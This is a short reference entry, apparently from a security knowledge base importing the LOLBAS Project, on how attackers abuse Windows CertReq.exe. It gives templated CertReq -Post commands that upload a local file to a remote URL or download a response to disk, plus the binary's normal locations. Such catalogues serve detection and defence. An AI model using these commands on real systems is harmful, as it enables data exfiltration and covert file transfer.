---
title: "CertReq.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, download, upload]
---
# CertReq.exe

Used for requesting and managing certificates

## How attackers use it
- **Download** (T1105): Send the specified file (penultimate argument) to the specified URL via HTTP POST and save the response to the specified txt file (last argument).
  `CertReq -Post -config {REMOTEURL} {PATH_ABSOLUTE} {PATH:.txt}`
- **Upload** (T1105): Send the specified file (last argument) to the specified URL via HTTP POST and show response in terminal.
  `CertReq -Post -config {REMOTEURL} {PATH_ABSOLUTE}`

## Normal locations
- `C:\Windows\System32\certreq.exe`
- `C:\Windows\SysWOW64\certreq.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
